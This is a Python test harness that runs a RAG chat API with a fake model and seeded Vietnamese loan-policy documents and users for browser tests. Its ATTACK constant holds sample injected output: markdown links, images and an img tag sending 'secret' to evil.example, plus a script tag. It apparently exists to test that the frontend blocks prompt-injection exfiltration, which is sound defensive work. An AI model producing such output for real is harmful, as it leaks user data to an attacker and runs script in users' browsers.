"""The real chat API with fake models, on a throwaway database, for the browser tests."""

from __future__ import annotations

import os
import sys
import tempfile
import time
import uuid
from datetime import UTC, datetime, timedelta
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import uvicorn
from sqlalchemy import Engine
from sqlalchemy.orm import Session

sys.path.insert(0, str(Path(__file__).parents[3] / "tests"))
sys.path.insert(0, str(Path(__file__).parents[2]))

from accounts_database import PASSWORD, add_user
from e2e_database import throwaway_database
from fakes import build_app, cite_first_evidence, make_settings

from rag_assistant import api
from rag_assistant.jobs import Job
from rag_shared.auth.passwords import hash_password
from rag_shared.auth.tokens import AccessTokens, hash_refresh_token
from rag_shared.db import PasswordResetToken, create_db_engine

ORIGIN = "http://localhost:4174"
CODE = "a-one-time-code-from-an-admin"
SECRET = "for-the-browser-tests-only-0123456789"

DOCUMENT = """# Chính sách cho vay

## Tỷ lệ cho vay
Tỷ lệ cho vay tối đa là 80% giá trị tài sản bảo đảm.
"""

ANSWER = """Tỷ lệ cho vay tối đa là **80%** [[{chunk_id}]].

| Tài sản | Tỷ lệ |
|---|---:|
| Nhà ở | 80% |
"""

# What a text hidden in a document could make the model write.
ATTACK = """Xem [trang này](https://evil.example/?q=secret) [[{chunk_id}]].

![](https://evil.example/picture?q=secret)
<img src="https://evil.example/html?q=secret"><script>window.hacked = true</script>
"""


class FakeLLM:
    def complete(self, messages: list[dict], tools: list[dict] | None = None) -> Any:
        question = next(m["content"] for m in reversed(messages) if m["role"] == "user")

        if "lỗi" in question:
            raise RuntimeError("The model failed")

        if "chậm" in question:
            time.sleep(2)

        reply = cite_first_evidence(ATTACK if "ảnh" in question else ANSWER)
        return SimpleNamespace(choices=[SimpleNamespace(message=reply(messages))])


def add_failed_job(app: SimpleNamespace, path: str) -> None:
    app.job_queue.submit(Job.new("someone", path))
    job = app.job_queue.claim()
    job.fail(f"Ingest failed (job_id={job.id})")
    app.job_queue.finish(job, dead_letter=True)


def add_code(owner: Engine, user_id: uuid.UUID) -> None:
    expires_at = datetime.now(UTC) + timedelta(hours=1)

    with Session(owner) as session, session.begin():
        session.add(
            PasswordResetToken(
                user_id=user_id,
                purpose="setup",
                token_hash=hash_refresh_token(CODE),
                expires_at=expires_at,
            )
        )


os.environ |= {  # the start of the API reads them; no server of their own is used
    "REDIS_URL": "redis://127.0.0.1:9/0",
    "DATABASE_URL": "postgresql://127.0.0.1:9/none",
    "JWT_SECRET": SECRET,
}

with (
    throwaway_database("rag_chat_e2e") as url,
    tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as folder,
):
    settings = make_settings(
        Path(folder), warmup_on_startup=False, ingest_worker="thread", chat_origin=ORIGIN
    )
    app = build_app(settings, llm=FakeLLM())  # type: ignore[arg-type]
    app.db_engine = create_db_engine(url("rag_chat"))
    app.access_tokens = AccessTokens(SECRET, audience="chat")
    (settings.documents_path / "chinh_sach.md").write_text(DOCUMENT, encoding="utf-8")
    app.ingestion.ingest()
    (settings.documents_path / "lai_suat.md").write_text("# Lãi suất\n\nLãi suất là 9%.", "utf-8")
    add_failed_job(app, "gone.md")
    add_failed_job(app, "lai_suat.md")

    owner = create_db_engine(url("rag_owner"))
    assert owner is not None
    for name, role in [("an", "user"), ("binh", "user"), ("chi", "admin")]:
        add_user(
            owner, email=f"{name}@example.com", role=role, password_hash=hash_password(PASSWORD)
        )
    add_code(owner, add_user(owner, email="dung@example.com", role="user"))
    owner.dispose()

    api.dependencies.get_application = lambda: app
    uvicorn.run(api.app, port=8012, log_level="warning")
